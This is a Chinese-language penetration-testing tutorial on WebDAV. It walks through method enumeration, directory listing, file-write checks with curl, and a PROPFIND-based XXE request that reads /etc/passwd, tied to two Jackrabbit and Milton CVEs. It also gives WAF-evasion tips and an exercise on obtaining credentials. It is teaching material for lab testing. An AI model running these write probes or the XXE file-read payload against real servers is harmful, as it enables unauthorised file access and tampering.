WebDAV：方法扩展与写文件
========================================

本节导学
----------------------------------------
学完本节，你能用 ``OPTIONS`` 判断一个站点是否开了 WebDAV、用 ``PROPFIND`` 列出目录、用 ``PUT`` 与 ``MKCOL`` 验证可写性，并能说清两个 XXE 类 CVE 各自打在哪一步。前置是 http/http 的方法语义与报文结构。真实工作中这一页是"文件上传绕过"之外的另一条写文件路径，常被漏扫。

能做什么
----------------------------------------
WebDAV（Web-based Distributed Authoring and Versioning）是一种基于 HTTP 1.1 协议的通信协议。它扩展了 HTTP 1.1，在 GET、POST、HEAD 等几个 HTTP 标准方法以外添加了一些新的方法，使应用程序可对 Web Server 直接读写，并支持写文件锁定、解锁以及版本控制等功能。

支持的方法按用途分四组，判据是"它改不改服务端状态"：

- ``OPTIONS``：获取服务器的支持（返回 ``Allow`` 与 ``DAV`` 头），无副作用，永远先跑它。
- ``GET``／``PUT``／``POST``／``DELETE``：资源操作，其中 ``PUT`` 直接写文件、``DELETE`` 直接删文件，危害最大。
- ``TRACE``：跟踪服务器，回显请求，可用于观察中间设备改了什么；现代服务器多已关闭。
- ``HEAD``、``MKCOL``\ （（（创建集合即目录）、``PROPFIND``／``PROPPATCH``\ （（（读、写属性）、``COPY``／``MOVE``\ （（（复制、移动）、``LOCK``／``UNLOCK``\ （（（加锁、解锁）。

判断要点：``OPTIONS`` 返回的 ``Allow`` 里出现 ``PROPFIND``、``MKCOL``、``PUT`` 三者中任意一个，基本可以判定 WebDAV 已启用；``DAV: 1,2`` 头进一步确认版本能力。

环境准备
----------------------------------------
一个开了 WebDAV 的本地服务最好用，测试时不要动生产目录：

::

    docker run -d --name lab-dav -p PORT:80 bytemark/webdav
    curl -s -i -X OPTIONS http://TARGET:PORT/

应看到：``HTTP/1.1 200 OK`` 与 ``Allow: OPTIONS, GET, HEAD, POST, DELETE, TRACE, PROPFIND, PROPPATCH, COPY, MOVE, LOCK, UNLOCK``，以及 ``DAV: 1,2``。判读要点：只开 ``GET/HEAD`` 的站点不必继续测；``Allow`` 里有 ``PUT`` 而站点又是静态站，就要立刻验证能不能落文件。

分步实操
----------------------------------------
第一步：方法枚举
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：先只读地问能力，不改任何东西。

::

    curl -s -i -X OPTIONS http://TARGET:PORT/
    curl -s -i -X OPTIONS http://TARGET:PORT/ -H 'Authorization: Basic TOKEN'
    curl -s -i -X TRACE http://TARGET:PORT/

应看到：未认证时可能只回 ``Allow: GET, HEAD, OPTIONS``；带凭证后多出 ``PROPFIND``、``PUT``；``TRACE`` 现代服务器多回 ``405``。判读要点：``Allow`` 会随身份变化，这一步必须分别用匿名与已认证身份各跑一次，否则会漏掉"认证后才开放"的写能力。

第二步：列目录
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：``PROPFIND`` 是 WebDAV 的"ls"，用 ``Depth`` 控制递归深度。

::

    curl -s -i -X PROPFIND http://TARGET:PORT/ -H 'Depth: 1' -H 'Content-Type: text/xml' \
      --data '<?xml version="1.0"?><propfind xmlns="DAV:"><allprop/></propfind>'
    curl -s -X PROPFIND http://TARGET:PORT/ -H 'Depth: infinity' | grep -o '<D:href>[^<]*' | head -20

应看到：返回 207 多状态响应，正文里是 ``<D:href>`` 列表；``Depth: infinity`` 能一次列出全部层级（多数服务器已禁用该深度）。判读要点：``207`` 是 WebDAV 的常态响应码，别把它当成"没成功"；``Depth: infinity`` 返回 ``403`` 说明服务端已收敛，但 ``Depth: 1`` 逐层走仍然可用。

第三步：验证可写性
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：用无害文件名验证，成功后再决定下一步。

::

    curl -s -i -X PUT http://TARGET:PORT/probe.txt --data 'ok'
    curl -s -i http://TARGET:PORT/probe.txt
    curl -s -i -X MKCOL http://TARGET:PORT/newdir/
    curl -s -i -X DELETE http://TARGET:PORT/probe.txt

应看到：``PUT`` 成功返回 ``201 Created`` 或 ``204 No Content``；随后 ``GET`` 能读回 ``ok``；``MKCOL`` 返回 ``201``；``DELETE`` 返回 ``204``。判读要点：``403`` 说明目录不可写或方法被禁，``409`` 常表示父目录不存在——先 ``MKCOL`` 再 ``PUT`` 是常见的绕过顺序。

第四步：用属性写入做进一步试探
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：``PROPPATCH`` 能改属性，历史上多次成为注入点。

::

    curl -s -i -X PROPPATCH http://TARGET:PORT/probe.txt -H 'Content-Type: text/xml' \
      --data '<?xml version="1.0"?><propertyupdate xmlns="DAV:"><set><prop><author>t</author></prop></set></propertyupdate>'

应看到：``207`` 且 ``propstat`` 里是 ``200 OK``；被禁用时回 ``403`` 或 ``405``。判读要点：这一步能写就说明属性层没有做输入约束，可继续查该实现的历史 CVE。

第五步：对着 CVE 复现思路
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：把两个已知漏洞放到同一条链上理解，而不是背编号。

- CVE-2015-1833：Apache Jackrabbit WebDAV 的 XXE，问题出在解析 WebDAV 请求体里的 XML 时未禁用外部实体，通过构造带外部实体的 ``PROPFIND``／``PROPPATCH`` 请求体即可读文件或发起内连。
- CVE-2015-7326：Milton WebDAV 的 XXE，同样是 XML 解析器允许外部实体，攻击面在 WebDAV 请求体的 XML 内容。

::

    curl -s -i -X PROPFIND http://TARGET:PORT/ -H 'Content-Type: text/xml' --data \
      '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]><propfind xmlns="DAV:"><prop><x>&x;</x></prop></propfind>'

应看到：有漏洞的实现会把 ``/etc/passwd`` 的内容反射进 ``207`` 响应；已修复的实现回 ``400`` 或忽略实体。判读要点：判据是"响应里是否出现文件内容"，而不是报错与否；这条链的成立条件是服务端解析 XML 时开启了外部实体，与 WebDAV 本身无关——同样的手法在 SOAP、SAML、SVG 上传里都能遇到。

验证与判读
----------------------------------------
成功判据：你能给出四项结论：是否启用 WebDAV、匿名与认证后各有哪些方法、目录能否写入、XML 解析是否允许外部实体。失败时先查三件事：

1. 请求是否被前置设备改写（``Via``、``X-Cache``）。
2. 是否需要 ``Depth`` 或 ``Content-Type`` 头才被正确处理。
3. 是否被 WAF 按方法名拦截（换大小写或用 ``X-HTTP-Method-Override`` 试试）。

常见坑
----------------------------------------
- 只看 ``OPTIONS`` 的匿名结果：认证后能力常常更多。
- 把 ``207`` 当失败：它是 WebDAV 的标准多状态响应。
- 直接 ``PUT`` 到根目录：多数实现只允许写子目录，先 ``MKCOL``。
- 认为 ``TRACE`` 一定关闭：老设备仍可能回显，能读到加了什么头。
- 见到 ``PROPFIND`` 就认定有 XXE：要看解析器是否开启外部实体，用无害实体先验证。

练习
----------------------------------------
1. 用 ``OPTIONS`` 对比匿名与认证后的 ``Allow`` 差异。
2. 用 ``PROPFIND`` 加 ``Depth: 1`` 列出一个目录的完整结构。
3. 依次用 ``MKCOL`` 与 ``PUT`` 落一个文件，再用 ``DELETE`` 清理。
4. 构造一个带内部实体的 ``PROPFIND``，判断目标是否解析外部实体。
5. 组合题：某站点只允许匿名 ``GET``，但认证后可 ``PUT``，说明你会如何拿到可用凭证、如何验证写入被执行，以及防护上应关掉哪几项。

小结
----------------------------------------
WebDAV 把 HTTP 从"读"扩展到"写"，风险也随之从信息泄露变成写入与 XML 解析。判据是 ``Allow`` 与 ``DAV`` 头、``PUT`` 的返回码、实体的反射，动作是先 ``OPTIONS`` 再 ``PROPFIND`` 再无害 ``PUT``。

参考链接
----------------------------------------
- `RFC 4918 HTTP Extensions for WebDAV <https://www.rfc-editor.org/rfc/rfc4918>`_
- `RFC 3253 Versioning Extensions to WebDAV <https://www.rfc-editor.org/rfc/rfc3253>`_
- `OWASP XML External Entity Prevention Cheat Sheet <https://cheatsheetseries.owasp.org/cheatsheets/XML_External_Entity_Prevention_Cheat_Sheet.html>`_
- `CVE-2015-1833 Apache Jackrabbit WebDAV XXE <https://nvd.nist.gov/vuln/detail/CVE-2015-1833>`_